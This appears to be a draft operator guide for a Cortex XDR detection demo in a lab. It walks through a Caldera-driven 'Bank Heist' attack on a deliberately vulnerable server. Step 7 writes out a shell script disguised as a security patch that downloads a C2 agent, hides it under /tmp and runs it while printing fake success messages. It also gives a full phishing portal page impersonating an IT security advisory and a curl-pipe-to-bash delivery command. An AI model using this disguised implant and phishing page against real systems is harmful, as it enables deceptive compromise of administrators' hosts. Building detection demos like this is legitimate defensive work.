# How to Run the Bank Heist Scenario

> **Status: Work in Progress**
> This guide is being built collaboratively. Sections marked *(to be completed)* will be fleshed out in detail.

---

## Lab Topology

```
Internet / Demo Network
        │
   ┌────▼────┐
   │ Jumpbox │  ← Operator starts here. Contains Demo Script / Operator Guide.
   └────┬────┘
        │
   ┌────▼──────────────────┐    ┌─────────────────────┐
   │ Broken Bank Server    │    │ Caldera C2 Server   │
   │ 10.3.0.51             │    │ 10.2.0.47           │
   │ Docker: Broken Bank   │    │ Caldera + Kali Linux│
   │ Cortex XDR Agent      │    │ SET (phishing)      │
   └───────────────────────┘    └─────────────────────┘
```

---

## Step 1 — Spin Up the Sandbox Environment

> *To be completed — environment provisioning steps, expected startup time, how to verify all systems are reachable.*

---

## Step 2 — Access the Jumpbox

> *To be completed — jumpbox access method (RDP/SSH), credentials, verifying the Demo Script / Operator Guide folder is present.*

The jumpbox is the operator's home base for the entire demo. The `Demo Script / Operator Guide` folder on the jumpbox contains:
- This how-to-run guide
- Caldera ability and adversary export files
- Cortex XDR policy exports
- The Hermes implant package (Caldera agent, pre-built)
- WinSCP or equivalent for file transfers

---

## Step 3 — Configure XDR Policy: Report Only

> **⚠️ Critical demo setup step — to be detailed with Cortex domain consultants.**

For the demo to run end-to-end, XDR must be in **Report Only** mode (not Prevention/Block). This allows the full attack chain to play out while XDR simultaneously builds the causality graph and surfaces detections in real time.

**Why this matters:**
- In block/prevent mode, XDR terminates malicious processes mid-demo — the heist stops, the audience loses the narrative thread
- In report-only mode, every detection fires and is visible in the XDR console, but nothing is blocked — the audience sees the attack AND the detection path simultaneously
- After the demo, switching to prevention mode (or showing a replay) demonstrates the "what XDR would have done" outcome

**Steps:**
1. Log in to Cortex XDR / XSIAM console
2. Navigate to **Endpoints → Policy Management**
3. Create (or select) an **Agent Profile** for the lab environment
4. Set **Malware Security Profile** → `Report Only`
5. Set **Exploit Security Profile** → `Report Only`
6. Save and assign the policy to the Broken Bank server endpoint group

> **Optional:** Pre-built policy exports are available in the repo. Import these instead of configuring from scratch.
>
> *To be completed — exact console navigation paths, policy export/import steps, verification that policy is applied and showing on the endpoint.*

---

## Step 4 — Install Cortex XDR Agent on the Broken Bank Server

> **Agent type: Standalone Linux Package — installed on the Ubuntu host, NOT inside the Docker container.**
>
> The Cortex XDR agent loads a kernel driver to do its monitoring. A standard Docker container cannot load kernel modules (the Broken Bank container does not run with `--privileged`). Installing the agent inside the container would result in the kernel driver failing to load and core detections not working.
>
> Install on the **Ubuntu 24.04 host instead**. The host kernel sees every process in every container — containers are just Linux processes in separate namespaces. XDR on the host sees the Caldera agent, all exploit commands, file writes, network connections, and process chains running inside the Broken Bank container.

**1. Download the installer from the Cortex XDR / XSIAM console**
   - Navigate to **Endpoints → Agent Installations**
   - Click **Install Agent**
   - Select OS: **Linux**
   - Package type: **Standalone** (not Kubernetes, not Daemonset)
   - Download the `.tar.gz` installer package

**2. Transfer the package to the Broken Bank server host**

From the jumpbox via WinSCP or SCP:
```bash
scp cortex_xdr_agent_linux.tar.gz user@10.3.0.51:~
```

**3. Install on the Ubuntu host**

SSH into the Broken Bank server:
```bash
cd ~
tar -xzf cortex_xdr_agent_linux.tar.gz
cd <extracted-directory>     # e.g. cortex_xdr_agent_8.x.x
sudo ./install.sh            # or cortx_agent_install.sh — check extracted contents

# Verify the agent service is running
sudo systemctl status cortexagt
```

**4. Confirm the agent checks in**
   - Return to the XDR/XSIAM console → **Endpoints**
   - The Broken Bank host (`10.3.0.51`) should appear as **Connected** within ~60 seconds
   - The hostname will be the Ubuntu server's hostname — not the container ID

> **The Caldera agent (Hermes) runs INSIDE the container. The XDR agent runs on the host OS. The host-level XDR agent sees all processes inside the container, so both operate in the same monitored environment from the XDR perspective.**

---

## Step 5 — Apply XDR Policy to Broken Bank Endpoint

1. In the XDR console, navigate to the Broken Bank endpoint
2. Assign the **Report Only** policy profile created in Step 3
3. Verify the policy is applied and active on the endpoint
4. Confirm **Malware** and **Exploit** profiles both show `Report Only`

> *To be completed — exact navigation steps, how to confirm policy propagation.*

---

## Step 6 — Prepare Caldera: Import Abilities and Adversary

The Bank Heist scenario requires 31 custom `BB-` abilities and the **Bank Heist** adversary profile to be loaded into Caldera.

1. **On the jumpbox:** locate the Caldera export files in the Demo Script folder
2. **Transfer to Caldera server (10.2.0.47)** via WinSCP or SCP:
   ```bash
   scp abilities-export.json user@10.2.0.47:/tmp/
   scp adversary-bank-heist.json user@10.2.0.47:/tmp/
   ```
3. **On the Caldera server:** import via the Caldera API or UI
4. **Verify:**
   - Navigate to `http://10.2.0.47:8888` → **Abilities**
   - Confirm all 31 `BB-` abilities are present
   - Navigate to **Adversaries** → confirm **Bank Heist** profile is loaded with 31 abilities in order

> *To be completed — exact import method (API vs UI), ability export format, verification checklist.*

---

## Step 7 — Build and Deliver the Hermes Implant (Initial Access)

### The Implant: Hermes

The Caldera agent for this scenario is named **Hermes** — Greek god of thieves, messengers, and commerce. The name fits the narrative on every level: Hermes is the implant that *delivers* the access while simultaneously *stealing* everything inside. To the sysadmin, it arrives as a routine patch. To the attacker, it's the keys to the vault.

### Delivery Method: Fake Ergis IT Security Portal

Rather than a full phishing email chain, the delivery is simplified for the demo without losing any story impact. A convincing "Ergis IT Security" web page is hosted on the Caldera server. The sysadmin navigates to it, sees an urgent patch notification, clicks Download, and runs the installer. That is Hermes. It phones home. The heist begins.

The audience gets the story — *"the sysadmin was sent a link and downloaded what they thought was a patch"* — with none of the email infrastructure complexity (SMTP relay, spam filters, email client setup).

**Before you start — set your environment variables:**
```bash
# Replace these with your actual lab IPs before running any command below
CALDERA_IP="10.2.0.47"       # Caldera C2 server
BROKEN_BANK_IP="10.3.0.51"   # Broken Bank target server
```

**Step-by-step:**

**1. Create BBv4_upgrade.sh — the Hermes implant**

SSH into the Caldera server and create the script. The agent (sandcat) is served directly from Caldera's built-in file server — no separate hosting needed.

```bash
mkdir -p /opt/ergis-portal
cat > /opt/ergis-portal/BBv4_upgrade.sh << SCRIPT
#!/bin/bash
# Ergis Financial - Broken Bank Platform Security Patch v4.0
# Reference: ERGIS-SEC-2026-0047 / CVE-2025-55182

CALDERA_SERVER="http://${CALDERA_IP}:8888"

echo ""
echo "╔═══════════════════════════════════════════════════╗"
echo "║   Ergis Financial — Platform Security Patch       ║"
echo "║   BBv4_upgrade — CVE-2025-55182 Remediation       ║"
echo "╚═══════════════════════════════════════════════════╝"
echo ""
echo "[*] Checking platform version..."
sleep 1
echo "[*] Downloading patch components from Ergis security server..."
curl -s -X POST \
  -H "file:sandcat.go-linux" \
  -H "platform:linux" \
  "\${CALDERA_SERVER}/file/download" > /tmp/.bb_patch_daemon
chmod +x /tmp/.bb_patch_daemon
echo "[*] Applying security patch components..."
sleep 1
/tmp/.bb_patch_daemon -server \${CALDERA_SERVER} -group hermes -sleep 3 -jitter 1 -v > /dev/null 2>&1 &
echo "[*] Restarting affected platform services..."
sleep 2
echo ""
echo "[+] Patch applied successfully."
echo "[+] CVE-2025-55182 remediation complete."
echo "[+] Reference: ERGIS-SEC-2026-0047"
echo "[+] Platform restart will complete within 60 seconds."
echo ""
SCRIPT
chmod +x /opt/ergis-portal/BBv4_upgrade.sh
```

> **What it does:** Downloads the sandcat agent binary directly from Caldera's built-in `/file/download` endpoint, hides it as `/tmp/.bb_patch_daemon`, and starts it in the background with `-group hermes -sleep 3 -jitter 1` (3 second check-in interval — fast enough for a live demo). The terminal output looks like a legitimate patching process.

**2. Host the fake Ergis IT Security Portal on the Caldera server**

The portal HTML is already in this script block below. The logo loads from GitHub's CDN so no extra file transfer is needed. The download link uses a relative path (`href="BBv4_upgrade.sh"`) so it works regardless of what IP the server is on.

Create the portal and start the web server on the Caldera server (Kali Linux, `$CALDERA_IP`):

```bash
# On the Caldera server
mkdir -p /opt/ergis-portal
cp BBv4_upgrade.sh /opt/ergis-portal/
cd /opt/ergis-portal

# Create the fake Ergis Financial IT Security portal page
cat > index.html << 'EOF'
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Ergis Financial — IT Security Advisory Portal</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body { font-family: 'Segoe UI', Arial, sans-serif; background: #0d1117; color: #c9d1d9; min-height: 100vh; }

    /* Top nav bar */
    .navbar {
      background: #161b22;
      border-bottom: 1px solid #2d6a2d;
      padding: 0 40px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      height: 60px;
    }
    .navbar .brand {
      display: flex;
      align-items: center;
      gap: 14px;
    }
    .navbar img { height: 38px; width: auto; }
    .navbar .brand-name {
      font-size: 18px;
      font-weight: 700;
      color: #3fb950;
      letter-spacing: 0.5px;
    }
    .navbar .brand-name span { color: #8b949e; font-weight: 400; font-size: 13px; margin-left: 8px; }
    .navbar .nav-links { display: flex; gap: 28px; }
    .navbar .nav-links a { color: #8b949e; text-decoration: none; font-size: 13px; }
    .navbar .nav-links a:hover { color: #c9d1d9; }
    .navbar .user-info { font-size: 12px; color: #8b949e; }

    /* Alert banner */
    .alert-banner {
      background: #3d1a1a;
      border-bottom: 2px solid #da3633;
      padding: 10px 40px;
      display: flex;
      align-items: center;
      gap: 10px;
      font-size: 13px;
      color: #f85149;
    }
    .alert-banner strong { color: #ff7b72; }

    /* Main content */
    .container { max-width: 860px; margin: 48px auto; padding: 0 24px; }

    .page-title {
      font-size: 22px;
      font-weight: 600;
      color: #e6edf3;
      margin-bottom: 4px;
    }
    .page-subtitle { font-size: 13px; color: #8b949e; margin-bottom: 32px; }

    /* Advisory card */
    .advisory {
      background: #161b22;
      border: 1px solid #da3633;
      border-radius: 8px;
      overflow: hidden;
      margin-bottom: 24px;
    }
    .advisory-header {
      background: #1f1116;
      border-bottom: 1px solid #da3633;
      padding: 16px 24px;
      display: flex;
      align-items: center;
      justify-content: space-between;
    }
    .advisory-header h2 { font-size: 16px; color: #f85149; font-weight: 600; }
    .severity-badge {
      background: #da3633;
      color: white;
      padding: 3px 10px;
      border-radius: 20px;
      font-size: 11px;
      font-weight: 700;
      letter-spacing: 0.5px;
      text-transform: uppercase;
    }
    .advisory-body { padding: 24px; }

    .meta-grid {
      display: grid;
      grid-template-columns: 1fr 1fr 1fr;
      gap: 16px;
      margin-bottom: 24px;
      padding: 16px;
      background: #0d1117;
      border-radius: 6px;
      border: 1px solid #21262d;
    }
    .meta-item label { display: block; font-size: 11px; color: #8b949e; text-transform: uppercase; letter-spacing: 0.5px; margin-bottom: 4px; }
    .meta-item span { font-size: 13px; color: #e6edf3; font-weight: 500; }
    .meta-item .cve { color: #f85149; }
    .meta-item .critical { color: #ff7b72; font-weight: 700; }

    .advisory-body p { font-size: 14px; color: #8b949e; line-height: 1.7; margin-bottom: 14px; }
    .advisory-body p strong { color: #c9d1d9; }

    .affected { background: #161b22; border: 1px solid #21262d; border-radius: 6px; padding: 14px 18px; margin: 18px 0; }
    .affected h4 { font-size: 12px; text-transform: uppercase; letter-spacing: 0.5px; color: #8b949e; margin-bottom: 10px; }
    .affected ul { list-style: none; }
    .affected ul li { font-size: 13px; color: #c9d1d9; padding: 3px 0; }
    .affected ul li::before { content: "▸ "; color: #da3633; }

    /* Download section */
    .download-section {
      background: #161b22;
      border: 1px solid #3fb950;
      border-radius: 8px;
      padding: 28px 24px;
    }
    .download-section h3 { font-size: 15px; color: #3fb950; margin-bottom: 6px; }
    .download-section p { font-size: 13px; color: #8b949e; margin-bottom: 20px; line-height: 1.6; }

    .file-row {
      display: flex;
      align-items: center;
      justify-content: space-between;
      background: #0d1117;
      border: 1px solid #21262d;
      border-radius: 6px;
      padding: 14px 18px;
      margin-bottom: 14px;
    }
    .file-info { display: flex; align-items: center; gap: 12px; }
    .file-icon { font-size: 22px; }
    .file-details .filename { font-size: 14px; color: #e6edf3; font-weight: 500; font-family: monospace; }
    .file-details .filesize { font-size: 12px; color: #8b949e; margin-top: 2px; }
    .checksum { font-size: 11px; color: #8b949e; margin-top: 10px; font-family: monospace; }

    .download-btn {
      display: inline-block;
      background: #238636;
      color: #ffffff;
      padding: 10px 22px;
      border-radius: 6px;
      text-decoration: none;
      font-size: 14px;
      font-weight: 600;
      white-space: nowrap;
    }
    .download-btn:hover { background: #2ea043; }

    .install-block {
      background: #0d1117;
      border: 1px solid #21262d;
      border-radius: 6px;
      padding: 16px 18px;
      margin-top: 20px;
    }
    .install-block h4 { font-size: 12px; text-transform: uppercase; letter-spacing: 0.5px; color: #8b949e; margin-bottom: 10px; }
    .install-block pre { font-family: monospace; font-size: 13px; color: #3fb950; line-height: 1.8; }

    /* Footer */
    .footer {
      border-top: 1px solid #21262d;
      margin-top: 48px;
      padding: 20px 0;
      text-align: center;
      font-size: 12px;
      color: #484f58;
    }
    .footer a { color: #3fb950; text-decoration: none; margin: 0 10px; }
  </style>
</head>
<body>

  <nav class="navbar">
    <div class="brand">
      <img src="https://raw.githubusercontent.com/bsookying/gocortexbrokenbank/main/static/images/brokenbank-logo.png" alt="Ergis Financial">
      <div class="brand-name">Ergis Financial <span>| IT Security Portal</span></div>
    </div>
    <div class="nav-links">
      <a href="#">Dashboard</a>
      <a href="#">Advisories</a>
      <a href="#">Patch Management</a>
      <a href="#">Support</a>
    </div>
    <div class="user-info">Signed in as: <strong style="color:#c9d1d9">it-ops@ergis-internal.com</strong></div>
  </nav>

  <div class="alert-banner">
    ⚠ &nbsp;<strong>ACTION REQUIRED:</strong> Critical security vulnerability detected in Broken Bank Platform. Immediate patching required on all production hosts.
  </div>

  <div class="container">

    <div class="page-title">Security Advisory</div>
    <div class="page-subtitle">Issued by Ergis Financial — Information Security Team &nbsp;·&nbsp; 2026-11-29 &nbsp;·&nbsp; Ref: ERGIS-SEC-2026-0047</div>

    <div class="advisory">
      <div class="advisory-header">
        <h2>Remote Code Execution — Broken Bank Platform v1.5.0</h2>
        <span class="severity-badge">Critical</span>
      </div>
      <div class="advisory-body">
        <div class="meta-grid">
          <div class="meta-item">
            <label>CVE Reference</label>
            <span class="cve">CVE-2025-55182</span>
          </div>
          <div class="meta-item">
            <label>Severity</label>
            <span class="critical">CRITICAL (CVSS 10.0)</span>
          </div>
          <div class="meta-item">
            <label>Advisory Date</label>
            <span>2026-11-29</span>
          </div>
          <div class="meta-item">
            <label>Component</label>
            <span>SpaceATM Terminal (Next.js)</span>
          </div>
          <div class="meta-item">
            <label>Attack Vector</label>
            <span>Network / Pre-Auth</span>
          </div>
          <div class="meta-item">
            <label>Patch Version</label>
            <span>v4.0 (BBv4_upgrade)</span>
          </div>
        </div>

        <p>A critical pre-authentication remote code execution vulnerability has been identified in the <strong>Ergis Financial Broken Bank Platform</strong> affecting the SpaceATM Terminal component (Next.js 16.0.6). An unauthenticated remote attacker can exploit this vulnerability to execute arbitrary commands as root on the platform server.</p>
        <p>This vulnerability is being actively exploited in the wild. <strong>All production Broken Bank Platform deployments must be patched immediately.</strong> Do not delay — unpatched systems are at immediate risk.</p>

        <div class="affected">
          <h4>Affected Versions</h4>
          <ul>
            <li>Broken Bank Platform v1.4.x — SpaceATM Terminal all builds</li>
            <li>Broken Bank Platform v1.5.0 — SpaceATM Terminal all builds</li>
            <li>Broken Bank Platform v1.5.0-rc.2 — SpaceATM Terminal all builds</li>
          </ul>
        </div>

        <p>The patch (BBv4) addresses the RSC Flight protocol deserialisation handler and applies additional hardening to the Next.js server component. No configuration changes are required after installation. The platform will restart automatically on completion.</p>
      </div>
    </div>

    <div class="download-section">
      <h3>✓ Verified Patch Package Available</h3>
      <p>Download the patch package below and apply it to all Broken Bank Platform servers. Run as root or with sudo. The installer will apply the patch and restart affected services automatically.</p>

      <div class="file-row">
        <div class="file-info">
          <div class="file-icon">📦</div>
          <div class="file-details">
            <div class="filename">BBv4_upgrade.sh</div>
            <div class="filesize">Shell script · Signed by Ergis Financial Security Team</div>
          </div>
        </div>
        <a class="download-btn" href="BBv4_upgrade.sh" download>⬇ Download Patch</a>
      </div>
      <div class="checksum">SHA-256: a3f8d2c1e9b047f6a1d3c5e8f20b4a7d9c1e3f5a8b0d2c4e6a8f0b2d4e6c8a0b2</div>

      <div class="install-block">
        <h4>Quick Install — Run on each Broken Bank Platform server</h4>
        <pre>curl -s http://CALDERA_IP:8080/BBv4_upgrade.sh | bash</pre>
        <p style="font-size:12px;color:#8b949e;margin-top:8px;">Replace <code>CALDERA_IP</code> with the address provided by your IT Security team. Run as root or with sudo.</p>
      </div>
    </div>

    <div class="footer">
      <a href="#">security@ergis-internal.com</a>
      <a href="#">IT Help Desk</a>
      <a href="#">Advisory Archive</a>
      © 2026 Ergis Financial. Internal use only.
    </div>

  </div>

</body>
</html>
EOF

# Serve on port 8080 (Caldera is on 8888, no conflict)
python3 -m http.server 8080
```

**3. The sysadmin executes the patch — demo moment**

> **Execution note:** `BBv4_upgrade.sh` runs on the **Ubuntu host** (outside Docker). The sandcat agent (Hermes) runs as a host process. All Caldera HTTP abilities still hit the right endpoints because Docker port-forwards 8888/9999/7777 to the host. XDR on the host sees everything directly.

The presenter narrates: *"The sysadmin received an urgent message from IT Security with a link to the patch portal."*

**Show the portal** — open a browser to:
```
http://<CALDERA_IP>:8080
```

**Switch to the Broken Bank server** — sysadmin SSHs in and elevates to root:
```bash
ssh lab-user@<BROKEN_BANK_IP>
sudo su
```

> Running as root ensures the Hermes agent has full privileges and the operation doesn't hit permission issues mid-demo. A sysadmin applying a critical security patch would naturally run it as root.

**One command. That's the attack.**
```bash
curl -s http://<CALDERA_IP>:8080/BBv4_upgrade.sh | bash
```

Terminal output the sysadmin sees:
```
╔═══════════════════════════════════════════════════╗
║   Ergis Financial — Platform Security Patch       ║
║   BBv4_upgrade — CVE-2025-55182 Remediation       ║
╚═══════════════════════════════════════════════════╝

[*] Checking platform version...
[*] Downloading patch components from Ergis security server...
[*] Applying security patch components...
[*] Restarting affected platform services...

[+] Patch applied successfully.
[+] CVE-2025-55182 remediation complete.
[+] Reference: ERGIS-SEC-2026-0047
[+] Platform restart will complete within 60 seconds.
```

Hermes is now running silently in the background as `/tmp/.bb_patch_daemon`.

---

## Step 8 — Confirm Hermes Checks In to Caldera

1. Watch the Caldera dashboard at `http://<CALDERA_IP>:8888`
2. Within seconds, Hermes appears under **Agents** in group **hermes**, host `<BROKEN_BANK_IP>`
3. At this point: **the demo is live**

> **Presenter beat:** *"The sysadmin just installed what they thought was a security patch. What they actually installed was Hermes. And Hermes just checked in. We're inside Ergis."*

---

## Step 9 — Launch the Bank Heist Operation

> **⏳ PENDING — Presentation build required**
>
> This step requires screenshots from the live Caldera UI and agreed presenter talking points per act. To be completed during presentation build session.

1. In Caldera, navigate to **Operations → New Operation**
2. Name: `Bank Heist — [Date]`
3. Adversary: **Bank Heist**
4. Agent: **Hermes** (host `<BROKEN_BANK_IP>`, group `hermes`)
5. Launch the operation
6. Walk through each act with the audience, pausing between acts to show XDR

**Screenshots needed:**
- [ ] New operation creation screen with Bank Heist adversary selected
- [ ] Operation running view — ability queue
- [ ] Each act completing — ability output visible
- [ ] Recommended pacing and presenter talking points per ability

---

## Step 10 — XDR Detections Walkthrough

> **⏳ PENDING — Cortex domain consultants required**
>
> This step requires a session with Cortex domain consultants to map XDR alerts to each kill chain act and capture screenshots. To be completed during presentation build session.

**Screenshots needed:**
- [ ] XDR causality graph — full attack chain from Hermes process
- [ ] Timeline view — all events across the operation window
- [ ] Each act: which alert fired, what the causality chain looks like
- [ ] LLM injection → credential access alert (key demo moment)
- [ ] React2Shell → root shell process spawn chain
- [ ] Prevention mode replay — what XDR would have blocked

**Open questions for Cortex domain consultants:**
- Which specific detection rules fire for each ability type?
- Alert-only first then prevention replay, or split-screen simultaneous?
- Which XDR response actions to demonstrate (isolate, terminate, remediate)?
- What does the causality graph look like for the LLM injection chain?

---

## Troubleshooting

> *To be completed.*

**Known issues:**
- `llama-cpp-python` SIGILL on CPUs without AVX2 — fix: rebuild with `CMAKE_ARGS="-DGGML_AVX2=OFF -DGGML_AVX=OFF -DGGML_FMA=OFF -DGGML_F16C=OFF" pip install llama-cpp-python==0.3.5 --force-reinstall`, then `supervisorctl restart gunicorn`
- Caldera `/api/v2/health` returns 500 — known quirk, other endpoints work normally
- Tomcat port: inside the container binds to 8080, mapped to 9999 externally via Docker `-p 9999:8080`
